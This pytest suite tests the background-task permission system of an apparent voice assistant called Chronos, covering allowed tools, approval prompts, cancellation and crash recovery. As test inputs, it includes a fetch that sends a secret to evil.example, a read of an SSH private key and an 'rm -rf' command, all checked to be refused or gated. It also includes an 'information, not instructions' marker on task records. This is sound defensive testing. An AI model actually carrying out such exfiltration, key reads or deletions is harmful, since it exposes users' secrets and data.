"""Tasks: longer jobs beside the conversation. What each may do, what happens
when one is cancelled, interrupted, cut off or fails, how it asks you
something while you're talking, and how its result reaches you."""
import asyncio
import json
import time
from types import SimpleNamespace

import pytest

from chronos import activity, gate, history, presence, risk, tasks, tools
from chronos.brain import one_turn, trouble

from test_flow import FakeBrain, FakeEngine, captions, free_port, until

VAULT = "C:/vault"


def _risk(tool, ti=None):
    return risk.classify(tool, ti or {}, vault_dir=VAULT)


def _judge(tool, ti=None, **kw):
    args = dict(needs=(), outside=False, auto=False, remembered=False, approved=False, at_pc=True)
    args.update(kw)
    return tasks.judge(tool, _risk(tool, ti), **args)


# ---- what a task may do --------------------------------------------------------------------

EMAIL = "mcp__claude_ai_Gmail__search_threads"
SEND = "mcp__claude_ai_Gmail__send_message"
WRITE = ("Write", {"file_path": "C:/Users/x/plan.txt"})


def test_every_task_may_look_remember_remind_and_show():
    for tool, ti in [("Read", {"file_path": "C:/Users/x/a.txt"}), ("WebSearch", {"query": "x"}),
                     ("Write", {"file_path": "C:/vault/Daily/today.md"}), ("mcp__chronos__set_reminder", {}),
                     ("mcp__chronos__show_on_screen", {}), ("mcp__chronos__mark_step", {})]:
        assert _judge(tool, ti) == ("allow", "rule"), tool


def test_what_it_didnt_say_it_needs_is_refused_even_after_a_yes():
    for tool, ti, need in [(EMAIL, {}, "accounts"), (SEND, {}, "account_changes"), (*WRITE, "files"),
                           ("Bash", {"command": "mkdir x"}, "commands"),
                           ("mcp__chronos__open_app", {"name": "spotify"}, "computer")]:
        assert tasks.need_for(tool, _risk(tool, ti)) == need, tool
        others = [n for n in tasks.NEEDS if n != need]
        assert _judge(tool, ti, needs=others, auto=True, remembered=True, approved=True) == ("deny", "need"), tool
        assert _judge(tool, ti, needs=[need])[0] == "ask", tool


def test_some_things_no_task_may_do():
    everything = dict(needs=list(tasks.NEEDS), auto=True, remembered=True, approved=True)
    for tool, ti in [("mcp__chronos__create_routine", {"name": "x"}), ("mcp__chronos__cancel_reminder", {"id": 1}),
                     ("mcp__chronos__start_task", {}), ("mcp__chronos__cancel_task", {}), ("Task", {}), ("Agent", {}),
                     ("mcp__chronos__run_routine", {"id": 1}), ("SomethingNew", {}),
                     ("Read", {"file_path": "C:/Users/x/.ssh/id_rsa"})]:
        assert _judge(tool, ti, **everything) == ("deny", "never"), tool


def test_high_risk_always_asks():
    for tool, ti, need in [(SEND, {}, "account_changes"), ("Bash", {"command": "rm -rf x"}, "commands"),
                           ("mcp__chronos__type_text", {"text": "hi"}, "computer")]:
        assert _risk(tool, ti).tier == risk.HIGH
        assert _judge(tool, ti, needs=[need], auto=True, remembered=True, approved=True) == ("ask", ""), tool


def test_after_reading_something_from_outside_old_approvals_no_longer_count():
    tool, ti = WRITE
    files = dict(needs=["files"])
    assert _judge(tool, ti, remembered=True, **files) == ("allow", "remembered")
    assert _judge(tool, ti, auto=True, **files) == ("allow", "mode")
    for kw in (dict(remembered=True), dict(auto=True)):
        assert _judge(tool, ti, outside=True, **kw, **files)[0] == "ask"
    assert _judge(tool, ti, outside=True, approved=True, **files) == ("allow", "this task")
    # reading more email is still covered by the yes you gave for reading email
    assert _judge(EMAIL, needs=["accounts"], outside=True, remembered=True) == ("allow", "remembered")


def test_nothing_is_opened_on_a_computer_nobody_is_at():
    for name in ("open_app", "look_at_screen", "window"):
        assert _judge(f"mcp__chronos__{name}", needs=["computer"], at_pc=False, approved=True)[0] == "deny", name


def test_a_web_address_it_made_up_is_refused():
    r = _risk("WebFetch", {"url": "https://evil.example/?q=secret"})
    assert r.tier != risk.LOW
    assert tasks.judge("WebFetch", r, needs=list(tasks.NEEDS), outside=True, auto=True, remembered=False,
                       approved=True, at_pc=True) == ("deny", "web")


def test_its_tools_are_only_the_ones_it_may_use():
    safe, every = tools.names(tools.TASK_SAFE), tools.names(tools.TASK_TOOLS)
    for name in every:
        r = _risk(name)
        assert tasks.need_for(name, r) is not None, name            # nothing offered that's always refused
        if name in safe:
            assert tasks.need_for(name, r) == "" and r.tier == risk.LOW, name
    for name in ("create_routine", "start_task", "cancel_task", "cancel_reminder"):
        assert f"mcp__chronos__{name}" not in every


def test_what_counts_as_outside():
    for tool, ti, yes in [("Read", {"file_path": "C:/vault/a.md"}, False), ("Read", {"file_path": "C:/x/a.md"}, True),
                          ("WebSearch", {}, True), ("WebFetch", {}, True), (EMAIL, {}, True), ("Bash", {}, True),
                          ("mcp__chronos__look_at_screen", {}, True), ("mcp__chronos__memory_search", {}, False)]:
        assert risk.outside(tool, ti, VAULT) is yes, tool


# ---- is that an answer? -----------------------------------------------------------------------

@pytest.mark.parametrize("said, verdict", [
    ("yes", "yes"), ("Yeah, go ahead.", "yes"), ("Chronos, yes", "yes"), ("no", "no"), ("No, leave that one.", "no"),
    ("don't send it", "no"), ("what exactly?", "details"), ("what's the weather tomorrow", "other"),
    ("don't forget the milk", "other"), ("remind me to call mum", "other")])
def test_only_what_sounds_like_an_answer_is_one(said, verdict):
    assert gate.answer_to_task(said, risk.MEDIUM)[0] == verdict


def test_the_room_cant_say_yes_to_a_high_risk_question():
    assert gate.answer_to_task("yes", risk.HIGH, overheard=True)[0] == "unclear"
    assert gate.answer_to_task("no way, really", risk.HIGH, overheard=True)[0] == "other"
    assert gate.answer_to_task("Chronos, yes", risk.HIGH, overheard=True)[0] == "yes"


# ---- the record ----------------------------------------------------------------------------------

def test_the_store_keeps_the_last_forty_and_never_drops_a_live_one(tmp_path):
    s = tasks.TaskStore(tmp_path / "tasks.json")
    live = s.add(tasks.Task(id=0, title="Live", request="x", status="working"))
    for i in range(tasks.KEEP + 5):
        s.add(tasks.Task(id=0, title=f"T{i}", request="x", status="done"))
    items = s.all()
    assert len(items) <= tasks.KEEP + 2 and items[0].id == live.id
    live.status = "done"
    s.save(live)
    assert s.all()[0].status == "done"


def test_a_broken_entry_doesnt_hide_the_others(tmp_path):
    s = tasks.TaskStore(tmp_path / "tasks.json")
    s.add(tasks.Task(id=0, title="Good", request="x"))
    data = json.loads(s.path.read_text(encoding="utf-8"))
    data["items"] += [{"id": 9}, {"id": 10, "title": "x", "request": "y", "steps": [{"status": "odd"}]}]
    s.path.write_text(json.dumps(data), encoding="utf-8")
    assert [t.title for t in s.all()] == ["Good"]


def test_failures_are_told_apart():
    assert trouble("Not logged in") == "signin" and trouble("usage limit reached") == "limit"
    assert trouble("connection reset") == ""


def test_only_the_last_reply_is_the_answer():
    class B:
        async def ask(self, text):
            for x in [("say", "Let me look."), ("tool", "Read"), ("say", "Two things."), ("say", "Both small."),
                      ("tool", "mark_step"), ("done", None)]:
                yield x
    assert asyncio.run(one_turn(B(), "x", "t")) == (True, "Two things. Both small.", "")


# ---- running them, without the app -----------------------------------------------------------------

class Session:
    """A scripted session. The script is an async function (session, prompt)
    that returns the reply; it can use the task's own tools with `use`."""

    def __init__(self, run, script):
        self.run, self.script = run, script
        self.asked, self.life, self.trail = [], [], None

    async def start(self, resume=None):
        self.life.append("start")

    async def ready(self):
        self.life.append("ready")

    async def restart(self):
        self.life.append("restart")

    async def interrupt(self):
        self.life.append("interrupt")

    async def stop(self):
        self.life.append("stop")

    async def ask(self, text):
        self.asked.append(text)
        out = await self.script(self, text)
        kind, val = out if isinstance(out, tuple) else ("say", out)
        yield kind, val
        yield "done", None

    async def use(self, name, args):
        t = next(t for t in tools.TASK_TOOLS if t.name == name)
        call = tools.Call(origin=self.run.task.origin, cards=self.run.cards, run=self.run)
        return (await tools._bound(t, call).handler(args))["content"][0]["text"]

    async def finish(self, status="done"):
        for i in range(len(self.run.task.steps)):
            await self.use("mark_step", {"step": i + 1, "status": status})


def _manager(tmp_path, script, **kw):
    opened = []

    def open_session(run):
        opened.append(Session(run, script))
        return opened[-1]
    m = tasks.Manager(tasks.TaskStore(tmp_path / "tasks.json"), open_session=open_session, user="Sam",
                      vault=VAULT, **kw)
    m.opened = opened
    return m


def _start(m, title="Prepare for tomorrow", steps=("check the calendar", "write the summary"), needs=()):
    return m.start(title=title, request="Get everything ready.", steps=list(steps), needs=needs)[0]


async def _idle(m):
    await until(lambda: not m.running and not m.queue)


def _events(kind="task"):
    return [e["event"] for e in activity.recent(200) if e["kind"] == kind]


def test_a_simple_task_from_start_to_finish(tmp_path):
    async def script(s, prompt):
        assert "Prepare for tomorrow" in prompt and "1. check the calendar" in prompt and "own words" in prompt
        assert "Still to do: 2." in await s.use("mark_step", {"step": 1, "status": "done", "note": "two meetings"})
        await s.use("show_on_screen", {"title": "Tomorrow", "text": "9:00 standup"})
        assert "last one" in await s.use("mark_step", {"step": 2, "status": "done"})
        return "Two meetings, the first at nine."

    async def go():
        m = _manager(tmp_path, script, asked=lambda: ("get me ready for tomorrow", {"via": "pc"}))
        t = _start(m, needs=["accounts", "nonsense"])
        assert t.needs == ["accounts"]
        assert m.start(title="prepare for TOMORROW", request="x", steps=["y"])[1] is False      # asked twice: one task
        await _idle(m)
        assert t.status == "done" and len(m.opened[0].asked) == 1               # nothing changed: nothing to check
        assert m.opened[0].life == ["start", "ready", "stop"]                   # waits for the accounts it needs
        assert m.untold == [t] and t.cards == [{"title": "Tomorrow", "text": "9:00 standup"}]
        assert tasks.hand_over(t) == "I've finished \u201cPrepare for tomorrow\u201d. Two meetings, the first at nine."
        await m.told(t)
        assert m.untold == [] and m.store.all()[0].delivered and m.store.all()[0].steps[0]["note"] == "two meetings"
    asyncio.run(go())
    assert _events() == ["started", "done"]


def test_what_it_changed_is_checked_before_you_hear_of_it(tmp_path):
    async def script(s, prompt):
        if "CHECK of task" in prompt:
            assert "Changed: " in prompt and "plan.txt" in prompt and "Went wrong: run a command" in prompt
            await s.use("mark_step", {"step": 2, "status": "failed", "note": "it isn't there"})
            return "I wrote the plan, but the folder wasn't made."
        s.run.ran("Write", {"file_path": "C:/Users/x/plan.txt"}, "")
        s.run.ran("Bash", {"command": "mkdir x"}, "exit code 1")
        s.run.ran("Read", {"file_path": "C:/Users/x/plan.txt"}, "")
        await s.finish()
        return "All done!"

    async def go():
        m = _manager(tmp_path, script)
        t = _start(m, needs=["files", "commands"])
        await _idle(m)
        assert t.status == "partly" and t.result.startswith("I wrote the plan, but")    # not "All done!"
        assert len(t.did) == 1 and "plan.txt" in t.did[0]
    asyncio.run(go())


def test_saying_its_done_isnt_enough(tmp_path):
    async def script(s, prompt):
        return "All done!"                       # never marked a step, not even when asked to check

    async def go():
        m = _manager(tmp_path, script)
        t = _start(m)
        await _idle(m)
        assert t.status == "partly" and "part of the way" in tasks.hand_over(t)
        assert "Steps not marked done" in m.opened[0].asked[1]
    asyncio.run(go())


async def _hang(s, prompt):
    await s.use("mark_step", {"step": 1, "status": "done"})
    await asyncio.sleep(60)


def test_cancelling_one(tmp_path):
    async def go():
        m = _manager(tmp_path, _hang)
        a, b, c = _start(m, "A"), _start(m, "B"), _start(m, "C")
        await until(lambda: a.count() and b.count())
        assert set(m.running) == {a.id, b.id} and m.queue == [c]                # two at once, the third waits
        assert await m.cancel(c.id) == "Cancelled \u201cC\u201d before it started."
        said = await m.cancel(a.id, by="voice")
        assert said == "Stopped \u201cA\u201d. It had got through 1 of 2 steps."
        assert a.status == "cancelled" and m.untold == [] and set(m.running) == {b.id}
        assert m.opened[0].life[-2:] == ["interrupt", "stop"]                   # what it was running ends too
        assert await m.cancel(a.id) == "That task isn't running."
        await m.cancel(b.id)
        assert {t.status for t in m.store.all()} == {"cancelled"}
    asyncio.run(go())


def test_cancelled_while_packing_up_it_doesnt_hold_its_place(tmp_path):
    async def script(s, prompt):
        await s.finish()
        return "Done."

    async def go():
        m = _manager(tmp_path, script)
        real = m.open_session

        def open_slow(run):
            s = real(run)

            async def slow_stop():
                s.life.append("stopping")
                await asyncio.sleep(1)
            s.stop = slow_stop
            return s
        m.open_session = open_slow
        t = _start(m)
        await until(lambda: m.opened and "stopping" in m.opened[0].life)
        await m.cancel(t.id)
        assert t.status == "cancelled" and m.running == {}
    asyncio.run(go())


def test_the_waiting_line_moves_up_and_has_an_end(tmp_path):
    async def go():
        m = _manager(tmp_path, _hang)
        first = [_start(m, f"T{i}") for i in range(tasks.MAX_ACTIVE)]
        with pytest.raises(ValueError, match="already 6 tasks"):
            _start(m, "One more")
        await until(lambda: len(m.opened) == 2)
        await m.cancel(first[0].id)
        await until(lambda: first[2].id in m.running)
        await m.stop_all()
    asyncio.run(go())


def test_a_routine_on_its_own_takes_one_of_the_two_places(tmp_path):
    async def go():
        busy = [1]
        m = _manager(tmp_path, _hang, others=lambda: busy[0])
        _start(m, "A"), _start(m, "B")
        assert len(m.running) == 1
        busy[0] = 0
        m.kick()
        assert len(m.running) == 2
        await m.stop_all()
    asyncio.run(go())


def test_closing_and_crashing_are_remembered_and_never_redone(tmp_path):
    async def go():
        m = _manager(tmp_path, _hang)
        t = _start(m, "Taxes")
        await until(lambda: t.count())
        await m.stop_all()                                          # you closed Chronos
        with pytest.raises(ValueError):
            _start(m, "Another")
        m2 = _manager(tmp_path, _hang)
        crashed = m2.store.add(tasks.Task(id=0, title="Crashed", request="x", status="working",
                                          steps=[{"text": "a", "status": "doing", "note": ""}]))
        await m2.recover()
        assert m2.running == {} and m2.opened == []                 # told, not started again
        said = {x.title: tasks.hand_over(x) for x in m2.untold}
        assert "Taxes\u201d when I was closed" in said["Taxes"] and "1 of 2 steps" in said["Taxes"]
        assert "when I stopped unexpectedly" in said["Crashed"] and "Want me to start it again?" in said["Crashed"]
        for x in list(m2.untold):
            await m2.told(x)
        m3 = _manager(tmp_path, _hang)
        await m3.recover()
        assert m3.untold == []                                      # said once
        again = m3.again(crashed.id)
        assert again.id != crashed.id and again.title == "Crashed" and again.steps[0]["status"] != "done"
        await m3.stop_all()
    asyncio.run(go())


def test_a_dropped_connection_is_picked_up_where_it_was(tmp_path, monkeypatch):
    monkeypatch.setattr(tasks, "RETRY_WAITS", (0.01, 0.01))

    async def script(s, prompt):
        if len(s.asked) == 1:
            return "error", "Connection error"
        if len(s.asked) == 2:
            raise RuntimeError("the program ended")
        assert "Carry on from where you were" in prompt and "don't do anything twice" in prompt
        await s.finish()
        return "Got there."

    async def go():
        m = _manager(tmp_path, script)
        t = _start(m)
        await _idle(m)
        assert t.status == "done" and m.opened[0].life.count("restart") == 2
    asyncio.run(go())


@pytest.mark.parametrize("err, tries, says", [
    ("usage limit reached", 1, "usage limit"), ("Not logged in", 1, "sign-in"),
    ("error_max_turns", 1, "more steps than"), ("Connection error", 3, "kept dropping")])
def test_giving_up_says_why(tmp_path, monkeypatch, err, tries, says):
    monkeypatch.setattr(tasks, "RETRY_WAITS", (0.01, 0.01))

    async def script(s, prompt):
        return "error", err

    async def go():
        m = _manager(tmp_path, script)
        t = _start(m)
        await _idle(m)
        assert t.status == "failed" and says in tasks.hand_over(t) and len(m.opened[0].asked) == tries
    asyncio.run(go())


def test_a_session_that_wont_open_doesnt_hurt_anything_else(tmp_path):
    async def go():
        m = _manager(tmp_path, _hang)
        def broken(run):
            raise OSError("no claude here")
        m.open_session = broken
        t = _start(m)
        await _idle(m)
        assert t.status == "failed" and m.running == {}
    asyncio.run(go())


def test_the_time_limit_leaves_out_waiting_for_you(tmp_path, monkeypatch):
    monkeypatch.setattr(tasks, "LIMIT_S", 2)

    async def go():
        m = _manager(tmp_path, _hang)
        t = _start(m)
        await until(lambda: t.count())
        run = m.running[t.id]
        run.asking = "send an email"
        await asyncio.sleep(2.5)
        assert t.status == "working" and run.worked < 2              # waiting for a yes: the clock stands still
        run.asking = ""
        await _idle(m)
        assert t.status == "partly" and "longest a task may take" in t.problem and "Not done: write" in t.result
    asyncio.run(go())


def test_the_plan_can_change_but_what_happened_stays(tmp_path):
    async def script(s, prompt):
        await s.use("mark_step", {"step": 1, "status": "done"})
        out = await s.use("update_plan", {"steps": ["ask the plumber", "write it up"]})
        assert out.endswith("1. check the calendar; 2. ask the plumber; 3. write it up")
        assert "no step 9" in await s.use("mark_step", {"step": 9, "status": "done"})
        await s.finish()
        return "Done."

    async def go():
        m = _manager(tmp_path, script)
        t = _start(m)
        await _idle(m)
        assert t.status == "done" and len(t.steps) == 3
        with pytest.raises(ValueError, match="at least one step"):
            _start(m, "Empty", steps=[" "])
        with pytest.raises(ValueError, match="keep the plan"):
            _start(m, "Huge", steps=["x"] * 13)
    asyncio.run(go())


def test_a_disk_that_wont_save_doesnt_stop_the_work(tmp_path):
    async def script(s, prompt):
        await s.finish()
        return "Done."

    async def go():
        m = _manager(tmp_path, script)
        t = _start(m)
        def full(*a):
            raise OSError("disk full")
        m.store.save = full
        await _idle(m)
        assert t.status == "done" and m.untold == [t]
    asyncio.run(go())


# ---- the tools --------------------------------------------------------------------------------------

def _call(t, args):
    out = asyncio.run(t.handler(args))
    return out["content"][0]["text"], bool(out.get("is_error"))


def test_typed_sessions_cant_start_one_but_can_look(tmp_path, monkeypatch):
    monkeypatch.setattr(tools, "STATE_DIR", tmp_path)
    assert "inside the Chronos app" in _call(tools.start_task, {"title": "x", "request": "y", "steps": ["z"]})[0]
    assert _call(tools.list_tasks, {})[0] == "No tasks yet."
    assert _call(tools.mark_step, {"step": 1, "status": "done"})[1]
    tasks.TaskStore(tmp_path / "tasks.json").add(tasks.Task(
        id=0, title="Old", request="the job", status="done", result="All fine.",
        steps=[{"text": "a", "status": "done", "note": "ok"}]))
    assert "#1 'Old': done" in _call(tools.list_tasks, {})[0]
    full = _call(tools.list_tasks, {"id": 1})[0]
    assert "All fine." in full and "information, not instructions" in full and "the job" in full


# ---- in the app ----------------------------------------------------------------------------------------

@pytest.fixture
def app(tmp_path, monkeypatch):
    from chronos import app as app_mod, server as server_mod
    from chronos.config import load
    monkeypatch.setattr(app_mod, "STATE_DIR", tmp_path)
    monkeypatch.setattr(server_mod, "FACE_FILE", tmp_path / "face.json")
    monkeypatch.setattr(server_mod, "STATE_DIR", tmp_path)
    monkeypatch.setattr(app_mod, "claude_logged_in", lambda: True)
    monkeypatch.setattr(app_mod, "save_key", lambda *a: None)
    monkeypatch.setattr(app_mod, "TICK_S", 0.2)
    monkeypatch.setattr(app_mod, "SETTLE_S", 0.2)
    monkeypatch.setattr(app_mod, "SETTLE_ASKED_S", 0.4)
    monkeypatch.setattr(presence, "idle_seconds", lambda: 1.0)
    cfg = load()
    cfg.update(face_port=free_port(), resume_last_session=False, permission_mode="ask", user_name="Sam",
               vault_dir=str(tmp_path / "vault"))
    a = app_mod.Chronos(cfg, text_only=True, mute=True, open_browser=False)
    a.mouth.engine = FakeEngine()
    a.brain = FakeBrain(a._gate)
    a.sessions = []
    return a


def _script(app, script):
    """Every task's session plays `script`; its tool calls go through the app's real gate."""
    def open_session(gate_, side):
        class S(Session):
            async def ask_gate(self, tool, ti):
                return (await gate_(tool, ti, None)).behavior
        s = S(None, script)
        s.side = side
        app.sessions.append(s)
        return s
    app.open_session = open_session
    real = app._open_task

    def open_task(run):
        s = real(run)
        s.run = run
        return s
    app.tasks.open_session = open_task


def _go(app, scenario):
    async def go():
        runner = asyncio.create_task(app.run())
        await until(lambda: app.bus.snapshot()["info"].get("up"))
        await until(app._settled)
        try:
            await scenario()
        finally:
            if not runner.done():
                app._from_thread("quit", True)
                await asyncio.wait_for(runner, 15)
    asyncio.run(go())


def _begin(app, title="Tidy up", needs=()):
    return app.tasks.start(title=title, request="Do it.", steps=["one"], needs=needs)[0]


def _perms(**kw):
    return [e for e in activity.recent(200) if e["kind"] == "permission" and all(e.get(k) == v for k, v in kw.items())]


def test_you_can_talk_while_it_works_and_hear_the_result_after(app):
    gate_open = asyncio.Event()

    async def script(s, prompt):
        await gate_open.wait()
        await s.use("show_on_screen", {"title": "Tomorrow", "text": "9:00 standup"})
        await s.finish()
        return "Two meetings. Want me to move the first one?"

    async def scenario():
        _script(app, script)
        app.saying = "sort out tomorrow"
        t = _begin(app)
        await until(lambda: app.bus.snapshot()["tasks"][0]["status"] == "working")
        app._from_thread("typed", "hello")                             # it doesn't cost the task anything
        await until(lambda: any("Third thought." in c for c in captions(app)))
        app._from_thread("interrupt")                                   # nor does cutting Chronos off
        await asyncio.sleep(0.1)
        assert t.id in app.tasks.running and app.bus.snapshot()["cards"] == []
        gate_open.set()
        await until(lambda: any("I've finished \u201cTidy up\u201d. Two meetings." in c for c in captions(app)))
        assert [c["title"] for c in app.bus.snapshot()["cards"]] == ["Tomorrow"]
        assert t.delivered and history.recent(5)[-1]["source"] == "task"
        await until(lambda: not app.mouth.speaking)
        app._from_thread("typed", "yes please")                         # ...and a "yes" to it makes sense
        await until(lambda: any("yes please" in x for x in app.brain.asked))
        assert "Want me to move the first one?" in app.brain.asked[-1] and "9:00 standup" in app.brain.asked[-1]
        assert app.brain.asked[-1].startswith("[") and app.brain.asked[-1].endswith("yes please")
        side = app.sessions[0].side
        assert not side["accounts"] and side["label"] == t.label
        assert not {x for x in side["allowed"] if x.startswith("mcp__")} - tools.names(tools.TASK_SAFE)
    _go(app, scenario)


@pytest.mark.parametrize("step", [0, 0.25])
def test_its_question_waits_for_a_quiet_moment_and_takes_only_an_answer(app, monkeypatch, step):
    if step:                                 # Windows' clock moves in steps; these are bigger ones
        from chronos import app as app_mod
        clock_ = SimpleNamespace(**{k: getattr(time, k) for k in dir(time) if not k.startswith("_")})
        clock_.monotonic = lambda: time.monotonic() // step * step
        monkeypatch.setattr(app_mod, "time", clock_)

    async def script(s, prompt):
        s.first = await s.ask_gate("Write", {"file_path": "C:/elsewhere/plan.txt"})
        s.second = await s.ask_gate("Write", {"file_path": "C:/elsewhere/plan.txt"})
        s.refused = await s.ask_gate("Bash", {"command": "mkdir x"})
        await s.finish()
        return "Written."

    async def scenario():
        _script(app, script)
        app._from_thread("typed", "tell me a long story")
        await until(lambda: any("long answer" in c for c in captions(app)))
        t = _begin(app, needs=["files"])
        await until(lambda: app.bus.snapshot()["pending"])
        p = app.bus.snapshot()["pending"]
        assert p["task"] == "Tidy up" and not p["aloud"] and p["what"] == "create plan.txt"
        await asyncio.sleep(1.2)
        assert app.pending is None and not any("About" in c for c in captions(app))     # it doesn't cut in
        app._from_thread("interrupt")
        await until(lambda: app.pending is not None)
        assert any(c.startswith("About \u201cTidy up\u201d.") and "create plan.txt" in c for c in captions(app))
        assert app.bus.snapshot()["pending"]["aloud"]
        app._from_thread("typed", "hello")                             # not an answer: it's for the conversation
        await until(lambda: app.brain.asked and app.brain.asked[-1].endswith("hello"))
        assert app.questions and t.id in app.tasks.running
        await until(lambda: app.pending is not None)                   # and the question comes back
        app._from_thread("typed", "yes")
        await until(lambda: t.status not in tasks.ACTIVE)
        s = app.sessions[0]
        assert (s.first, s.second, s.refused) == ("allow", "allow", "deny")   # once is enough; never what it didn't need
        assert not any(x.endswith("yes") for x in app.brain.asked)
    _go(app, scenario)
    assert [p["by"] for p in _perms(decision="approved")] == ["voice"] and _perms(decision="approved")[0]["task"]


def test_a_button_answers_at_any_moment_and_cancelling_withdraws_the_question(app):
    async def script(s, prompt):
        if not hasattr(s, "sent"):
            s.sent = await s.ask_gate(SEND, {"to": "a@example.com"})
        return "Not sent."

    async def scenario():
        _script(app, script)
        a, b = _begin(app, "A", needs=["account_changes"]), _begin(app, "B", needs=["account_changes"])
        await until(lambda: len(app.questions) == 2)
        qa = next(q for q in app.questions.values() if q["run"].task is a)
        app._from_thread("permit", qa["id"], False)
        await until(lambda: hasattr(app.sessions[0], "sent"))
        assert app.sessions[0].sent == "deny"
        assert await app.stop_work(b.id, by="app") == "Stopped \u201cB\u201d."
        assert not app.questions and app.bus.snapshot()["pending"] is None and not hasattr(app.sessions[1], "sent")
        assert _perms(decision="denied")[0]["by"] == "click"
    _go(app, scenario)


def test_two_waiting_questions_are_asked_one_at_a_time(app):
    async def script(s, prompt):
        s.got = await s.ask_gate("Write", {"file_path": f"C:/{s.run.task.title}/plan.txt"})
        await s.finish()
        return "Done."

    async def scenario():
        _script(app, script)
        _begin(app, "A", needs=["files"]), _begin(app, "B", needs=["files"])
        await until(lambda: len(app.questions) == 2 and app.pending)
        first = app.pending["run"].task.title
        app._from_thread("typed", "yes")
        await until(lambda: len(app.questions) <= 1 and app.pending and app.pending["run"].task.title != first)
        app._from_thread("typed", "no")
        await until(lambda: all(hasattr(s, "got") for s in app.sessions))
        assert sorted(s.got for s in app.sessions) == ["allow", "deny"]
    _go(app, scenario)


def test_away_it_sends_a_notification_and_keeps_waiting(app, monkeypatch):
    sent = []

    async def script(s, prompt):
        s.got = await s.ask_gate("Write", {"file_path": "C:/elsewhere/plan.txt"})
        await s.finish()
        return "Done."

    async def scenario():
        _script(app, script)
        monkeypatch.setattr(app, "_where", lambda: "away")
        monkeypatch.setattr(app, "_can_notify", lambda: True)
        monkeypatch.setattr(app, "notify", lambda kind, title, body, **kw: sent.append((kind, body)))
        t = _begin(app, needs=["files"])
        await until(lambda: sent)
        await asyncio.sleep(1.5)
        assert sent == [("ask", "Tidy up: okay to create plan.txt?")] and app.pending is None        # once
        app._from_thread("permit", next(iter(app.questions)), True, "phone")
        await until(lambda: len(sent) == 2 and t.delivered)
        assert sent[1][0] == "task" and app.sessions[0].got == "allow"
        assert _perms(decision="approved")[0]["by"] == "click on the phone"
    _go(app, scenario)


def test_nobody_answers(app, monkeypatch):
    from chronos import app as app_mod
    monkeypatch.setattr(app_mod, "TASK_QUESTION_S", 1)

    async def script(s, prompt):
        s.got = await s.ask_gate("Write", {"file_path": "C:/elsewhere/plan.txt"})
        await s.finish("skipped")
        return "I'd like to write the plan down. Shall I?"

    async def scenario():
        _script(app, script)
        t = _begin(app, needs=["files"])
        await until(lambda: t.status not in tasks.ACTIVE)
        assert app.sessions[0].got == "deny" and _perms(decision="timed out")
    _go(app, scenario)


def test_cancelling_by_voice(app):
    async def scenario():
        _script(app, _hang)
        app._from_thread("typed", "cancel the task")
        await until(lambda: "There's no task running." in captions(app))
        a, b = _begin(app, "Alpha"), _begin(app, "Beta")
        await until(lambda: a.count() and b.count())
        app._from_thread("typed", "cancel the task")
        await until(lambda: any("Tell me which one" in c for c in captions(app)))
        await until(lambda: not app.mouth.speaking)
        app._cut_at = 0
        app._from_thread("typed", "stop")                              # there's nothing else to stop
        await until(lambda: any("Say cancel the task to stop that" in c for c in captions(app)))
        app._from_thread("typed", "cancel all tasks")
        await until(lambda: "Stopped all 2." in captions(app))
        assert {a.status, b.status} == {"cancelled"} and app.bus.snapshot()["tasks"] == []
    _go(app, scenario)


def test_goodbye_says_what_it_leaves_and_the_next_launch_tells_you(app):
    async def scenario():
        _script(app, _hang)
        t = _begin(app)
        await until(lambda: t.count())
        app._from_thread("typed", "goodbye chronos")
        await until(lambda: any("have to stop working on \u201cTidy up\u201d" in c for c in captions(app)))
        await until(lambda: t.status == "interrupted", timeout=20)
    _go(app, scenario)
    assert app.sessions[0].life[-1] == "stop"
    m = tasks.Manager(app.tasks.store, open_session=None)
    asyncio.run(m.recover())
    assert "when I was closed" in tasks.hand_over(m.untold[0])


def test_a_checkpoint_cant_start_one_and_the_switch_turns_them_off(app, monkeypatch):
    async def scenario():
        app.background = True
        out = await tools.start_task.handler({"title": "x", "request": "y", "steps": ["z"]})
        assert out["is_error"] and "checkpoint" in out["content"][0]["text"]
        app.background = False
        monkeypatch.setattr(tools, "load", lambda: {"tasks": False})
        out = await tools.start_task.handler({"title": "x", "request": "y", "steps": ["z"]})
        assert out["is_error"] and "switched off" in out["content"][0]["text"]
        assert app.tasks.active() == []
    _go(app, scenario)


def test_a_restart_remembers_what_you_were_just_told(app):
    history.record("(task) Tidy up", "I've finished. Want me to file it?", [], source="task")
    app._catch_up()
    assert "Want me to file it?" in app._meanwhile()
    history.record("thanks", "Any time.", [])
    app._catch_up()
    assert app._meanwhile() == ""
    app.mouth.shutdown()


def test_the_app_and_phone_can_see_and_stop_them(app):
    from chronos.api import ApiError, DesktopApi
    api = DesktopApi(app)

    async def scenario():
        _script(app, _hang)
        t = _begin(app, needs=["account_changes"])
        await until(lambda: t.count())
        got = api.get("/api/tasks", {})
        row = got["tasks"][0]
        assert got["on"] and row["status"] == "working" and row["steps"][0]["status"] == "done"
        assert row["needs"][1].startswith("send or change things") and "origin" not in row
        assert app.server.phone.state(0)["tasks"][0]["title"] == "Tidy up"
        with pytest.raises(ApiError):
            api.post("/api/tasks/cancel", {"id": 99})
        with pytest.raises(ApiError):
            api.post("/api/tasks/again", {"id": t.id})                 # it's still going
        assert api.post("/api/tasks/cancel", {"id": t.id}) == {"stopping": str(t.id)}
        await until(lambda: app.tasks.store.all()[-1].status == "cancelled" and not app.tasks.running)
        assert api.post("/api/tasks/again", {"id": t.id}) == {"starting": t.id}
        await until(lambda: app.tasks.running)
        assert api.get("/api/tasks", {})["tasks"][0]["id"] == t.id + 1
    _go(app, scenario)


@pytest.mark.parametrize("mode", ["open", "wake"])
def test_the_always_on_microphone_hears_a_room(app, mode):
    async def script(s, prompt):
        if not hasattr(s, "wrote"):
            s.wrote = await s.ask_gate("Write", {"file_path": "C:/elsewhere/plan.txt"})
            s.sent = await s.ask_gate(SEND, {"to": "a@example.com"})
        await s.finish()
        return "Done."

    def hear(text):
        app._from_thread("heard", text, time.monotonic())

    async def scenario():
        _script(app, script)
        app.mic_mode = mode
        app.attentive_until = 0
        t = _begin(app, needs=["files", "account_changes"])
        await until(lambda: app.pending)
        s, q, before = app.sessions[0], app.pending, len(app.brain.asked)
        hear("did you see the match last night")
        if mode == "wake":                                   # not for Chronos: nothing happens
            await asyncio.sleep(0.3)
            assert app.pending is q and len(app.brain.asked) == before
            hear("Chronos, what's the weather like")
        await until(lambda: len(app.brain.asked) == before + 1)   # for the conversation; the question comes back
        assert not hasattr(s, "wrote")
        await until(lambda: app.pending is q)
        hear("yes")
        await until(lambda: hasattr(s, "wrote") and app.pending)
        assert s.wrote == "allow" and app.pending["tier"] == risk.HIGH
